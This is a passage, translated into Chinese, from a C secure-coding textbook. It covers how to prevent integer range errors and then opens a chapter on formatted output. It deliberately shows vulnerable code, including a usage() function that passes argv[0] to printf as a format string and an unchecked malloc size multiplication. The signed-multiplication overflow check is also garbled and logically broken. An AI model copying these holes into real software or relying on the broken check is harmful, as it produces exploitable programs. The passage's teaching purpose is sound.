随后，范围限制由语言运行时强制执行。但是，C 编程语言缺乏类似机制，且带范围的整数类型不太可能成为 C 标准的一部分。幸运的是，可以使用一些避免策略来减少或消除整数类型范围错误的风险。

### 整数类型选择

开发安全代码的第一步是选择适当的数据类型。整数类型提供了整数数学集的有限子集模型。选择能够表示可能运行时值范围的整数类型，然后确保不超过这些范围。无符号整数值应用于表示永远不会为负的整数值，而有符号整数值应用于可能变为负的值。一般来说，应使用能够完全表示任何给定变量可能值范围的最小有符号或无符号类型以节省内存。当内存消耗不是问题时，您可以决定将变量声明为 signed int 或 unsigned int 以尽量减少潜在



转换错误。

例如，假设您需要将对象的大小表示为整数。您可以将对象的大小表示为 short int，如下面的声明所示：

```
short total = strlen(argv[1]) + 1;
```

然而，出于多种原因，这种做法并非最佳。首先，大小永远不会是负数，因此无需使用有符号整数类型。这样做会将可表示的值范围减半。其次，short 整数类型可能无法提供足够的对象大小范围。您可能记得，“其他整数类型”一节描述了无符号 size_t 类型，该类型由 C 标准委员会引入，用于表示对象大小。size_t 类型的变量保证足够精确，可以表示对象的大小，如下面的示例所示：

```
size_t total = strlen(argv[1]) + 1;
```

size_t 的上限由 SIZE_MAX 宏指定。

ISO/IEC TR 24731-1:2007 和 C11 附录 K 引入了一种新类型 rsize_t，它定义为 size_t，但明确用于保存单个对象的大小：

```
rsize_t total = strlen(argv[1]) + 1;
```

接受 rsize_t 类型参数的函数，如果这些参数的值大于 RSIZE_MAX，则会诊断出约束违规，因为极大的大小通常表明对象的大小计算错误。例如，负数在转换为 size_t 等无符号类型时会显示为非常大的正数。出于这些原因，有时限制对象大小范围以检测错误是有益的。对于具有大地址空间的机器，C11 建议将 RSIZE_MAX 定义为以下两者中的较小值，即使此限制小于某些合法但非常大的对象的大小：

- 支持的最大对象的大小
- SIZE_MAX >> 1

任何用于表示对象大小的变量，包括用作大小、索引、循环计数器和长度的整数值，如果可用应声明为 rsize_t，否则声明为 size_t。（参见 The CERT C Secure Coding Standard [Seacord 2008]，“INT01-C. 对于表示对象大小的所有整数值使用 rsize_t 或 size_t。”）让我们来看看整数变量既用作循环计数器又用作数组索引的情况：

点击此处查看代码图像

```
1 char a[MAX_ARRAY_SIZE] = /* initialize */;
2 size_t cnt = /* initialize */;
3
4 for (unsigned int i = cnt-2; i >= 0; i--) {
5   a[i] += a[i+1];
6 }
```

在这种情况下，变量 i 被赋予 2 到 MAX_ARRAY_SIZE + 1 范围内的值，循环从高到低计数（有时称为递减计数循环）。因此，当然，这段代码是不正确的，因为它没有考虑到无符号整数值会回绕。因此，i 的值永远不会小于 0，导致无限循环。将 i 的类型更改为 signed int 可以解决问题。但是，如果我们在此循环中将 i 声明为 signed int，我们会遇到其他问题：

点击此处查看代码图像

```
1 for (int i = cnt-2; i >= 0; i--) {
2   a[i] += a[i+1];
3 }
```

通常 SIZE_MAX > INT_MAX。例如，在 x86-32 架构上，int 是有符号 32 位值，size_t 是无符号 32 位值。这意味着实际对象可能大于 INT_MAX，因此 cnt-2 也可能大于 INT_MAX。在这种情况下，cnt-2 在因赋值给 i 而转换为 signed int 后，大小会表示为（可能很大的）负值。将此负值用作数组 a[] 的索引可能导致数组越界写入并产生可利用的漏洞。但是，在这种情况下，for 循环的控制表达式计算结果为 0，循环终止且不更改数组内容。

正确的解决方案是将 i 声明为 size_t 类型，如下面的示例所示：

点击此处查看代码图像

```
1 for (size_t i = cnt-2; i != SIZE_MAX; i--) {
2   a[i] += a[i+1];
3 }
```

尽管在本示例中 i 会回绕，但因为 `size_t` 是无符号类型，该行为由标准定义为模运算。

## 抽象数据类型

提供更好类型检查的一种方法是提供更好的类型。例如，使用无符号类型可以保证变量不包含负值。但是，此解决方案无法防止范围错误。

数据抽象可以以标准和扩展整数类型无法实现的方式支持数据范围。在 C 中可以实现数据抽象，尽管 C++ 提供了更多支持。例如，用于存储华氏温标下液态水温度的变量可以声明如下：

```
unsigned char waterTemperature;
```

使用 `waterTemperature` 表示 1 到 255 的无符号 8 位值就足够了：水的温度范围从 32 华氏度（冰点）到 212 华氏度（沸点）。但是，此类型无法防止溢出，还允许无效值（即 1–31 和 213–255）。

可以为此类型创建一个新的 `typedef`：

```
typedef unsigned char watertemp_t;
```

但是，`typedef` 永远不会创建新类型，只会为现有类型创建别名。

因此，声明为 `watertemp_t` 的变量的真实类型是 `unsigned char`，所以它完全匹配（不仅仅是兼容）。如果您使用 `unsigned char` 而不是 `watertemp_t`，编译器绝不应该报错；静态分析工具也不太可能报错，尽管有可能。因此，`typedef` 的两个主要好处是可读性和可移植性。`size_t` 类型是使用 `typedef` 实现可移植性的良好示例。

一种解决方案是创建一种抽象类型，其中 `waterTemperature` 是私有的，用户无法直接访问。此数据抽象的用户只能通过公共方法调用来访问、更新或操作此值。这些方法必须通过确保 `waterTemperature` 的值不超出有效范围来提供 `类型安全`。如果做得正确，就不可能发生整数类型范围错误。

此数据抽象在 C++ 和 C 中都易于编写。C 程序员可以指定 `create()` 和 `destroy()` 方法，而不是构造函数和析构函数，但无法重载运算符。创建可用的数据抽象不需要继承和其他 C++ 特性。The CERT C Secure Coding Standard [Seacord 2008]，“DCL12-C. 使用不透明类型实现抽象数据类型”，描述了使用私有（不透明）数据类型和信息隐藏来创建抽象数据类型。

## 任意精度算术

任意精度算术实际上提供了一种新的整数类型，其宽度仅受主机系统可用内存的限制。有许多任意精度算术包可用，主要用于科学计算。但是，它们也可以解决整数类型范围错误的问题，这些错误源于表示精度不足。

## GNU 多精度算术库 (GMP)

GMP 是一个用 C 编写的可移植库，用于对整数、有理数和浮点数进行任意精度算术。它旨在为需要比基本 C 类型直接支持的更高精度的应用程序提供尽可能快的算术。

GMP 强调速度而非简单和优雅。它使用复杂的算法、以完整字作为基本算术类型，以及经过精心优化的汇编代码。

## Java BigInteger

较新版本的 Java 开发工具包 (JDK) 在 `java.math` 包中包含一个 `BigInteger` 类。它提供任意精度整数以及 Java 所有原始整数运算符的类似物。虽然这对 C 程序员帮助不大，但它确实说明该概念对语言设计师来说并不陌生。

## C 语言解决方案

通过将任意精度整数添加到编译器的类型系统中，可以实现一种语言解决方案来防止整数算术溢出。与库解决方案相比，语言解决方案的优势包括以下几点：

- 将语言解决方案添加到现有代码中可能只需重新编译和测试即可。
- 阅读和理解代码会更容易（代码中没有到处都是需要学习和理解的第三方库函数）。





- 编译器对其进行优化的潜力是存在的（但并非强制要求）。

## 范围检查

在 C 中，整数范围检查的负担大多留给程序员。除非逻辑确保没有越界内存访问，否则用作数组索引的整数应进行范围检查。

C 中的每个整数表达式都有众所周知的结果类型。正如我们所见，绕回、溢出和转换都可能导致超出该类型范围的结果。为所有可能导致范围错误的操作提供范围检查可能会很棘手，因为典型程序可能有非常多的此类操作。检查所有这些操作可能会导致软件臃肿、难以阅读、执行缓慢且占用更多内存。

CERT C 安全编码标准 [Seacord 2008] 有几条规则用于防止范围错误：

- INT30-C. 确保无符号整数操作不会绕回。
- INT31-C. 确保整数转换不会导致数据丢失或被误解。
- INT32-C. 确保有符号整数操作不会导致溢出。

这些规则不要求消除所有潜在的范围错误。导致用于分配或访问内存的整数值的范围错误，比用于其他目的的整数更可能导致安全漏洞。

例如，INT30-C 要求，如果整数值以以下任何方式使用，则不允许其绕回：

- 在任何指针运算中，包括数组索引
- 作为对象的长度或大小（例如，可变长度数组的大小）
- 作为数组访问的边界（例如，循环计数器）
- 在类型为 `size_t` 或 `rsize_t` 的函数参数中（例如，作为内存分配函数的参数）
- 在安全关键代码中

例如，以下函数接受两个参数，分别指定给定结构的大小和要分配的结构数量。然后将这两个值相乘以确定要分配的内存大小。如果这两个值可能受到攻击者的影响，乘法操作很容易绕回，导致分配的内存太小。

点击此处查看代码图像

```c
void* CreateStructs(size_t StructSize, size_t HowMany) {
  return malloc(StructSize * HowMany);
}
```

在不可能发生范围错误的情况下，提供范围检查就不那么关键了。例如，在以下示例中，没有必要对 `i` 的后自增进行范围检查，因为逻辑保证不会发生范围错误，且数组访问永远不会越界：

点击此处查看代码图像

```c
/* ... */
char a[RSIZE_MAX];
for (rsize_t i = 0; i < RSIZE_MAX; i++) {
  a[i] = '\0';
}
/* ... */
```

绕回可能导致数据完整性问题，例如，如果恶意用户违反状态数据中的程序不变量。如果数据仅由恶意用户使用，则无需保证数据完整性，尽管无意中提供超出范围值的善意用户可能会欣赏错误被检测和报告。

有符号整数溢出更成问题，因为它是未定义行为，并可能导致陷阱（例如，x86-32 上的除法错误）。查找并消除可能导致陷阱的有符号整数溢出情况很重要（除非陷阱被捕获和处理）。当有符号整数溢出不导致陷阱时，应以一致的方式将其视为可能绕回的无符号整数值。

捕获溢出的一个问题是模糊溢出，即不影响结果值的中间计算中的溢出。例如，在二进制补码架构上，以下代码：

点击此处查看代码图像

```c
int x = /* nondeterministic value */;
x = x + 100 - 1000;
```

对于 `x > INT_MAX - 100` 的值会溢出，但在随后的减法过程中会溢回到可表示范围，从而产生正确的仿佛无限范围的整数值。对于 `x < INT_MIN + 900` 的值，此表达式也会溢出。

大多数编译器会执行常量折叠以将前面的表达式简化为 x - 900，从而消除模糊溢出的可能性。但是，在某些情况下，这是不可能的；例如：

```c
1 int x = /* nondeterministic value */;
2 int y = /* nondeterministic value */;
3 x = x + 100 - y;
```

由于此表达式无法优化，模糊溢出可能导致陷阱，并可能将潜在成功的操作转换为错误条件。

限制需要执行的测试数量的一种方法是将整数值的输入限制在永远不会导致超出范围整数值的范围内。应评估所有外部输入，以确定是否存在可识别的上界和下界。如果是，应由接口强制执行这些限制。任何可以限制过大或过小整数值输入的措施都有助于防止范围错误。此外，通过范围检查输入来发现的错误比将溢出和其他范围错误追溯到有故障的输入更容易纠正。

范围检查可以通过多种机制实现：

- 添加到现有逻辑中的前置条件或后置条件测试
- 打包到可重用库中的安全整数操作
- 可用于自动插入范围检查的编译器

以下各节将逐一探讨这些方法。

### 前置条件和后置条件测试

消除整数异常条件的一种方法是在操作前测试操作数的值，以防止溢出和绕回的发生。这种测试对于有符号整数溢出尤其重要，因为它是未定义行为，并在某些架构上可能导致陷阱（例如，x86-32 上的除法错误）。这些测试的复杂性差异很大。

添加两个无符号整数时，防止绕回的前置条件测试相对简单：

点击此处查看代码图像

```c
1 unsigned int ui1, ui2, usum;
2 /* Initialize ui1 and ui2 */
3 if ((UINT_MAX - ui1 < ui2)) {
4 /* handle error condition */
5 }
6 else {
7 usum = ui1 + ui2;
8 }
```

确保有符号乘法操作不会导致溢出的严格符合测试要复杂得多：

点击此处查看代码图像

```c
01 signed int sl1, sl2, result;
02 /* Initialize sl1 and sl2 */
03 if (sl2 > 0) {
04 if (sl1 > (INT_MAX / sl2)) {
05 /* handle error condition */
06 }
07 else {
08 result = sl1 * sl2;
09 }
10 else {
11 if (sl2 < (INT_MIN / sl1)) {
12 /* handle error condition */
13 }
14 else {
15 result = sl1 * sl2;
16 }
17 else if (sl2 > 0) {
18 if (sl1 < (INT_MIN / sl2)) {
19 /* handle error condition */
20 }
21 else {
22 if ((sl1!=0) && (sl2<(INT_MAX/sl1))) {
23 /* handle error condition */
24 }
25 }
26
27 result = sl1 * sl2;
```

*CERT C 安全编码标准* [Seacord 2008] 中展示了类似的前置条件测试示例，即 "INT30-C. 确保无符号整数操作不会绕回"、"INT31-C. 确保整数转换不会导致数据丢失或被误解" 和 "INT32-C. 确保有符号整数操作不会导致溢出"。

后置条件测试可用于检测无符号整数绕回，例如，因为这些操作具有定义良好的模运算行为。可以执行以下测试，以确保无符号加法操作的结果没有绕回：

点击此处查看代码图像

```c
1 unsigned int ui1, ui2, usum;
2
3 /* Initialize ui1 and ui2 */
4
5 usum = ui1 + ui2;
6 if (usum < ui1) {
7 /* handle error condition */
8 }
```

以这种方式检测范围错误可能代价相对较高，尤其是当代码必须严格符合标准时。通常，这些检查必须放置在可疑系统调用之前，这些系统调用在执行整数操作之前可能执行类似的检查，也可能不执行。调用者和被调用者之间的冗余测试是一种防御性编程风格，在 C 和 C++ 社区中已大体被摒弃。C 和 C++ 中的通常纪律是要求仅在每个接口的一侧进行验证。

此外，在现代硬件上分支可能代价高昂，因此程序员和实现者努力将分支排除在内部循环之外。这种代价反对要求应用程序员预先测试所有算术值以防止溢出等罕见情况。通过程序逻辑防止运行时溢出有时容易，有时复杂，有时极其困难。显然，某些溢出情况可以通过静态分析方法提前诊断。但是，无论这种分析多么出色，某些代码序列仍然无法在运行时之前检测出来。在大多数情况下，生成的代码比编译器可以生成的用于检测溢出的代码效率低得多。

### 安全整数库

安全整数库可用于提供安全的整数操作，这些操作要么成功，要么报告错误。必须专门开发代码以调用安全整数函数，而不是依赖内置运算符。这可能代价高昂，尤其是在保护现有代码时。它确实具有潜在的优势，即仅在需要时才插入对安全整数库函数的调用。

Michael Howard 编写了一个安全整数库的部分内容，该库使用特定于架构的机制来检测整数溢出条件 [Howard 2003a]。UAdd() 函数在 x86-32 架构上添加两个类型为 size_t 的参数：

点击此处查看代码图像

```c
1 bool UAdd(size_t a, size_t b, size_t *r) {
2 __asm {
3 mov eax, dword ptr [a]
4 add eax, dword ptr [b]
5 mov ecx, dword ptr [r]
6 mov dword ptr [ecx], eax
7 jc short j1
8 jmp short j2
9 mov eax, 1 // 0 is failure
10 j1:
11 xor al, al // 0 is failure
12 j2:
13 }
14 }
```

使用嵌入式 Intel 汇编指令阻止了移植到其他架构。这个特定的函数甚至无法移植到 x86-64，因为它假设 size_t 实现为 dword（32 位）值。

以下计算两个字符串组合长度的简短程序使用 UAdd() 调用并进行适当的错误条件检查。即使向总和添加 1 也可能导致溢出，因此两个加法操作都需要检查。

点击此处查看代码图像





```
01 int main(int argc, char *const *argv) {
02     unsigned int total;
03     if (UAdd(strlen(argv[1]), 1, &total) &&
04         UAdd(total, strlen(argv[2]), &total)) {
05         char *buff = (char *)malloc(total);
06         strcpy(buff, argv[1]);
07         strcat(buff, argv[2]);
08     } else {
09         abort();
10     }
11 }
```

Howard方法可用于C程序，但存在许多问题。使用嵌入式Intel汇编指令可能会干扰优化，为整数操作增加显著开销，并阻止移植到其他架构。这两个问题都可以通过用高性能算法替换汇编指令来解决，例如Henry S. Warren在《Hacker's Delight》[Warren 2003]一书中定义的算法。该库还有一个笨拙的接口，可以通过返回算术操作的结果，并用ISO/IEC TR 24731-1和C11定义的运行时约束处理机制替换状态报告机制来部分解决。然而，没有运算符重载，就需要嵌套函数调用来替代正常的内联算术操作。此外，对于添加小整数类型以利用整数提升来消除中间操作中的溢出，没有好的解决方案。仅此一个问题就有可能将可工作的程序变成导致范围错误的程序。

## 溢出检测

C标准定义了`<fenv.h>`头文件，以支持IEC 60559和类似浮点状态信息所需的浮点异常状态标志和定向舍入控制模式。此支持包括确定哪些浮点异常标志已被设置的能力。

在C中处理整数异常的一个潜在解决方案是提供一个询问函数（就像C为浮点数提供的那样），用于询问由执行各种整数操作的（编译器特定的）汇编代码维护的状态标志。如果在整数操作后调用询问函数并返回“无溢出”状态，则该值被可靠地正确表示。

在汇编代码级别，检测溢出的成本为零或近乎零。许多架构甚至没有“添加两个数字但不设置溢出或进位位”的指令；无论是否需要，检测都会免费发生。但只有特定的编译器生成器知道如何处理这些状态标志。

例如，可以通过将`<fenv.h>`头文件转换为提供对整数异常环境访问的等效`<ienv.h>`头文件来定义这些询问函数。该头文件将支持整数异常状态标志和类似的整数异常状态信息。

然而，任何`<ienv.h>`接口可以执行的操作，编译器都可以执行得更好。例如，编译器在某些情况下可以选择单个累积整数异常标志，在其他情况下可以选择每个变量一个标志，具体取决于涉及的特定表达式在速度和存储方面什么最高效。此外，运行时约束处理器的概念直到ISO/IEC TR 24731-1出版之前才存在。因此，在设计`<fenv.h>`时，C标准委员会定义了一个将全部负担放在程序员身上的接口。

浮点代码与整数代码不同，因为它包含舍入模式等概念，这些概念对于整数无需考虑。此外，浮点数有一个特定值NaN（非数字），表示表达式生成了无法表示的值。有时，浮点程序员希望在生成NaN时终止计算；而其他时候，他们希望打印出NaN，因为其存在传达了有价值的信息（并且一个NaN可能出现在正在打印的数组中间，而其余值是有效结果）。由于NaN的组合以及缺乏运行时约束处理器，程序员需要获得更多控制权。

一般来说，没有NaI（非整数）值，因此没有要求保留此类值以允许将其打印出来。因此，程序员不需要对每个操作后是否调用整数运行时约束处理器进行精细控制。没有此要求，最好保持代码简单，让编译器完成工作，编译器通常可以比单个应用程序员更可靠、更高效地完成此工作。

## 编译器生成的运行时检查

### Microsoft Visual Studio运行时错误检查

Visual Studio 2010及更早版本包含由/RTCc编译器标志启用的本机运行时检查，用于检测导致数据丢失的赋值。每当赋值导致数据丢失时，此选项都会导致运行时错误，包括向较小数据类型的强制转换：

```
int value = /* ... */;
unsigned char ch;
ch = (unsigned char)value;
```

使用掩码强制转换为较小类型，并故意清除高位：

```
ch = (unsigned char)(value & 0xFF);
```

Visual Studio 2010还包含runtime_checks pragma，用于禁用或恢复本机运行时检查，但不包含用于捕获其他运行时错误（例如溢出）的标志。

不幸的是，运行时错误检查在发布（优化）构建中不起作用。

### GCC -ftrapv标志

GCC提供了一个-ftrapv编译器选项，用于在运行时检测整数溢出，支持有限。GCC运行时系统为使用-ftrapv标志编译的程序中的加法、减法和乘法操作生成有符号溢出陷阱。这种陷阱是通过调用现有的可移植库函数来实现的，这些函数测试应用程序的后条件，并在结果表明发生整数错误时调用C库abort()函数。例如，GCC运行时系统中的以下函数用于检测由有符号16位整数相加导致的溢出：

单击此处查看代码图像

```
1 Wtype __addvsi3(Wtype a, Wtype b) {
2   const Wtype w = a + b;
3   if ((b > 0 ? w < a : w > a))
4     abort();
5   return w;
6 }
```

将两个操作数相加，并将结果与操作数进行比较，以确定是否发生了溢出条件。对于__addvsi3()，如果b是非负数且w < a，则发生了溢出并调用abort()。同样，如果b是负数且w > a，则调用abort()。

-ftrapv选项已知存在重大问题。__addvsi3()函数需要函数调用和条件分支，在现代硬件上可能代价高昂。另一种实现是测试处理器溢出条件码，但它需要汇编代码且不可移植。此外，GCC -ftrapv标志仅适用于有限的有符号操作子集，并且在检测到运行时溢出时总是导致abort()。关于如何以可靠且可维护的方式捕获有符号整数溢出的讨论在GCC社区中仍在进行中。

## 可验证的范围内操作

可验证的范围内操作通常优于将超出范围的值视为错误条件，因为处理这些错误已被证明会在实际应用程序中导致拒绝服务问题（例如，当程序中止时）。这种不正确处理的典型例子是Ariane 5运载火箭的失败，这是由于处理不当的转换错误导致处理器关闭造成的。

检测到即将发生整数溢出的程序可以触发陷阱，或者生成该系统可表示整数范围内的整数结果。某些应用程序（尤其是嵌入式系统）通过生成可验证的范围内结果来更好地处理，因为这允许计算继续，从而避免拒绝服务攻击。然而，在溢出的情况下继续生成整数结果时，必须考虑向用户返回什么整数结果。

饱和和modwrap算法以及受限范围使用技术生成的整数结果始终在定义的范围内。该范围在整数值MIN和MAX之间（包含两端），其中MIN和MAX是两个可表示的整数，且MIN小于MAX。

## 饱和语义

假设计算的数学结果由result表示，表5.12显示返回给用户的实际值。

## 表5.12. 由result返回给用户的值





| 数学结果范围 | 返回结果 |
| :--- | :--- |
| MAX < result | MAX |
| MIN <= result <= MAX | result |
| result < MIN | MIN |

在 C 标准中，有符号整数溢出会产生未定义行为，这意味着允许任何行为。因此，生成饱和的 `MAX` 或 `MIN` 结果是允许的。为无符号整数提供饱和语义将需要更改标准。对于有符号和无符号整数，目前没有办法要求饱和结果。如果将 `__Pragma (STDC SAT)` 之类的新标准范式添加到 C 标准中，则可以在不影响现有代码的情况下提供饱和语义。

虽然饱和语义可能适用于某些应用程序，但在安全关键代码中并不总是合适，因为异常整数值可能表明存在攻击。

## 模绕语义

在模绕语义（也称为*模运算*）中，整数值会“绕回”。也就是说，向 `MAX` 加 1 会产生 `MIN`。这是 C 标准中无符号整数的定义行为。它也是有符号整数的常见行为。然而，在许多应用程序中，使用饱和语义而不是模绕语义更为合理。例如，在计算大小（使用无符号整数）时，发生溢出时让大小保持在最大值，通常比突然变成一个非常小的值要好。

## 受限范围用法

避免整数溢出的另一个工具是仅使用有符号整数范围的一半。例如，使用 `int` 时，仅使用范围 [`INT_MIN/2`, `INT_MAX/2`]。这在 Fortran 中一直是一种行业技巧，而现在优化 C 编译器变得更加复杂，它在 C 中也可能很有价值。

考虑减法。如果用户输入表达式 `a - b`，其中 `a` 和 `b` 都在范围 [`INT_MIN/2`, `INT_MAX/2`] 内，那么对于典型的补码机器，结果将在范围 [`INT_MIN`, `INT_MAX`] 内。

现在，如果用户输入 `a < b`，通常会发生隐式减法。在没有条件码的机器上，编译器可能只需发出一条减法指令并检查结果是否为负。这是允许的，因为编译器可以假设没有溢出。如果所有显式用户生成的值都保持在范围 [`INT_MIN/2`, `INT_MAX/2`] 内，那么即使编译器在该硬件上执行此优化，比较也始终有效。

## 仿佛无限范围整数模型

为了使程序行为与程序员常用的数学推理更加一致，仿佛无限范围（AIR）整数模型保证整数值要么等同于使用无限范围整数所获得的值，要么会发生运行时异常。由此产生的系统更易于分析，因为未定义行为已被定义，并且分析器（无论是工具还是人类）可以安全地假设整数运算会产生 AIR 值或陷阱。该模型适用于有符号和无符号整数，尽管可以使用编译器选项在每个编译单元中启用或禁用其中任何一个。

陷阱通过调用运行时约束处理程序，或使用现有硬件陷阱（例如除以零）来调用运行时约束处理程序来实现。这些是 C11 附录 K 中定义的边界检查接口所使用的相同运行时约束处理程序。运行时约束处理程序可以自定义以执行任何操作。例如，它们可以调用 `abort()`、记录错误，或设置标志并继续（使用产生的不确定值）。

在 AIR 整数模型中，可以推迟捕获表示不正确的值，直到达到*观察点*或即将导致*关键未定义行为*为止。观察点发生在输出处，包括易失性访问。陷阱可能在溢出或截断与输出或关键未定义行为之间的任何时间发生。该模型提高了编译器的优化能力，同时不牺牲安全性和安全性。AIR 整数无法区分错误溢出和“模糊”溢出，这可能导致一些误报，并需要对其他正确的代码进行重构。

关键未定义行为是区分可以执行越界存储和不能执行越界存储的行为的一种手段。C11 附录 L 将越界存储定义为“在给定计算状态下，在运行时，（尝试）访问（3.1）将修改（或，对于声明为 volatile 的对象，获取）1 个或多个字节，这些字节位于本标准允许的范围之外。” C11 附录 L 还列出了特定的关键未定义行为。

在 AIR 整数模型中，当达到观察点且在发生任何关键未定义行为之前，输出中的任何整数值都被正确表示（“仿佛无限范围”），前提是陷阱未被禁用且未引发任何陷阱。鼓励优化，前提是不违反该模型。

模型中包含所有整数运算。指针运算（其结果为指针）不是 AIR 整数模型的一部分，但可以在 Safe-Secure C/C++ 方法中进行检查。

## 测试与分析

## 静态分析

无论是由编译器还是静态分析器执行，静态分析都可用于检测源代码中的潜在整数范围错误。一旦识别出这些问题，可以通过更改程序以使用适当的整数类型或添加逻辑来确保可能值的范围在所使用的类型范围内来纠正这些问题。静态分析容易产生 _误报_。误报是编译器或分析器错误地诊断为错误的编程构造。提供既健全（无假阴性）又完整（无假阳性）的分析是困难的（或不可能的）。出于此原因，不能依赖静态分析来识别所有可能的范围错误。一些静态分析工具会尝试最小化假阴性，这通常会导致大量误报。其他静态分析工具会尝试最小化误报，这通常会导致大量假阴性。您可能需要尝试各种编译器设置和静态分析器，以确定对您最有效的方法。

许多静态分析工具在诊断潜在转换错误方面比溢出或绕回更擅长。两个免费可用的开源静态分析工具示例是 ROSE 和 Splint。

## ROSE

ROSE 是一个开源编译器基础设施，用于构建面向大规模 Fortran 77/95/2003、C、C++、OpenMP 和 UPC 应用程序的源代码到源代码的程序转换和分析工具。ROSE 的预期用户可以是经验丰富的编译器研究人员，也可能是编译器经验很少的库和工具开发人员。ROSE 特别适合构建用于静态分析、程序优化、任意程序转换、领域特定优化、复杂循环优化、性能分析和网络安全的自定义工具。

CERT 开发了 ROSE 检查器，以检测和报告违反 _CERT C 安全编码指南_ 的情况。这些检查器可从 CERT ROSE Checkers SourceForge 项目下载。<sup>2</sup>

- 2. 参见 http://sourceforge.net/projects/rosecheckers/

## Splint

Splint 是一种用于静态检查 C 程序中安全漏洞和编码错误的工具。Splint 使用轻量级静态分析来检测程序中可能的漏洞。Splint 的分析与编译器执行的分析类似，可以通过利用添加到程序中的注释来检测广泛的实现缺陷。

## Microsoft Visual Studio

Visual Studio 2012 及更早版本在将整数值赋给较小的整数类型时会生成警告 (C4244)：

```
'conversion' conversion from 'type1' to 'type2', possible loss of data
```

如果 _type1_ 是 `int` 且 _type2_ 小于 `int`，则这是一条 4 级警告。否则，这是一条 3 级警告（将类型为 `__int64` 的值赋给类型为 `unsigned int` 的变量）。

以下程序片段生成 C4244：

单击此处查看代码图像

```
01 // C4244_level4.cpp
02 // compile with: /W4
03 int main()
04 {
05 unsigned short bb;
06 int b = 0, c = 0;
07 short a = b + c; // C4244
08 bb += c; // C4244
09 bb = bb + c; // C4244
10 }
```

## 测试

检查整数的输入值是一个很好的开始，但它不能保证对这些整数的后续操作不会导致溢出或其他错误条件。不幸的是，测试也不能提供任何保证；除了最简单的程序之外，不可能覆盖所有可能输入的范围。

如果正确应用，测试可以增强对代码安全性的信心。例如，整数漏洞测试应包括所有整数变量的边界条件。如果在代码中插入了类型范围检查，请测试它们是否正常工作



正确处理上下界。如果未包含边界测试，请针对所使用的各种整数大小测试最小和最大整数值。使用白盒测试来确定这些整数变量的类型，或者，在没有源代码可用的情况下，使用每种类型的各种最大值和最小值运行测试。

大多数由整数异常导致的漏洞在 C 和 C++ 中操作以空字符结尾的字节字符串时表现为缓冲区溢出。Fang Yu、Tevfik Bultan 和 Oscar Ibarra 提出了一种基于自动机的复合符号验证技术，该技术结合字符串分析与大小分析，旨在静态识别程序点处字符串表达式的所有可能长度，以消除缓冲区溢出错误 [Yu 2009]。该技术消除了对运行时检查的需求，其优势在于执行检查所需的时间可以有效地分摊到预期的运行时调用次数上。运行时属性检查（由 AIR 整数实现）检查程序执行是否满足某个属性。主动属性检查通过确定遵循相同程序路径的所有程序执行是否都满足该属性，来扩展运行时检查。

## 源代码审计

应对源代码进行审计或检查，以发现可能的整数范围错误。审计时，请检查以下内容：

- 整数变量类型正确。
- 整数类型范围已正确检查。
- 输入值根据其预期用途限制在有效范围内。
- 不能采用负值的整数（例如，用作索引、大小或循环计数器的整数）声明为无符号类型，并对上下界进行正确的范围检查。

## 5.7. 总结

整数漏洞源于数据丢失或误表示。防止这些漏洞的关键在于理解数字系统中整数行为的细微差别，并在系统的设计和实现中仔细应用这些知识。

将整数输入限制在有效范围内，可以防止引入可能用于溢出整数类型的任意大或任意小的数字。许多整数输入（例如，表示日期或月份的整数）都有明确定义的范围。其他整数有合理的上下界。例如，由于被认为是世界长寿之人的 Jeanne Calment 于 122 岁去世，因此将表示某人年龄的整数输入限制在 0 到 150 之间应该是合理的。对于某些整数，建立上限可能比较困难。可用性倡导者会反对施加任意限制，这在安全性和可用性之间引入了权衡。但是，如果您接受任意大的整数，则必须确保对这些值的操作不会导致整数错误，进而导致整数漏洞。

确保整数操作不会导致整数错误需要格外小心。Ada 等编程语言在强制执行整数类型范围方面做得很好，但如果您正在阅读本书，您可能不是在使用 Ada 进行编程。理想情况下，C 编译器总有一天会提供选项来生成检查溢出条件的代码。但在此之前，使用本章讨论的一种范围检查机制作为安全网是个好主意。

一如既往，在发现和预防整数漏洞时应用可用的工具、流程和技术是有意义的。静态分析和源代码审计对于查找错误很有用。源代码审计还为开发人员提供了一个论坛，用于讨论什么构成安全缺陷、什么不构成，并考虑可能的解决方案。动态分析工具结合测试，可以作为质量保证过程的一部分使用，特别是在正确评估边界条件时。

如果正确应用整数类型范围检查，并对可能超出范围的值（特别是由于外部操纵）使用安全的整数操作，则可以防止由整数范围错误导致的漏洞。

## 第 6 章 格式化输出

> Catherine：“为什么要作恶？”Gtz：“因为善事已经做过了。”Catherine：“谁做了？”Gtz：“上帝之父，而我则在即兴发挥。”
> 
> ——让-保罗·萨特，《魔鬼与善良的上帝》，第四幕，第四场

C 标准定义了接受可变数量参数（包括格式字符串）的格式化输出函数。格式化输出函数的示例包括 `printf()` 和 `sprintf()`。

- 1. 格式化输出起源于 Fortran，并于 1972 年通过 M. E. Lesk 在 1973 年撰写的一份关于“可移植 I/O 包”的内部备忘录中描述的可移植 I/O 包进入 C 语言。该包经过重新加工，成为 C 标准 I/O 函数。

示例 6.1 展示了一个 C 程序，该程序使用格式化输出函数提供关于未提供的必需参数的使用信息。由于可执行文件可能被重命名，用户输入的实际程序名称（`argv[0]`）作为参数传递给 `main()` 第 13 行的 `usage()` 函数。第 6 行对 `snprintf()` 的调用通过将格式字符串中的 `%s` 替换为 `pname` 的运行时值来构建使用字符串。最后，第 8 行调用 `printf()` 输出使用信息。

### 示例 6.1. 打印使用信息

点击此处查看代码图像

```
01 #include <stdio.h>
02
03 #include <string.h>
04
05 void usage(char *pname) {
06   char usageStr[1024];
07   snprintf(usageStr, 1024,
08           "Usage: %s <target>\n", pname);
09   printf(usageStr);
10 }
11
12 int main(int argc, char * argv[]) {
13   if (argc > 0 && argc < 2) {
14     usage(argv[0]);
15     exit(-1);
16   }
17 }
```

该程序实现了一种常见的编程惯用法，特别是针对 UNIX 命令行程序。但是，此实现存在缺陷，可被利用来运行任意代码。但是，这是如何实现的？（提示：这不涉及缓冲区溢出。）

格式化输出函数由格式字符串和可变数量的参数组成。格式字符串实际上提供了一组由格式化输出函数解释的指令。通过控制格式字符串的内容，用户实际上可以控制格式化输出函数的执行。

格式化输出函数是可变参数函数，这意味着它们接受可变数量的参数。C 语言中可变参数函数实现的局限性导致了格式化输出函数使用中的漏洞。在详细检查格式化输出函数之前，以下部分将检查可变参数函数。

### 6.1. 可变参数函数

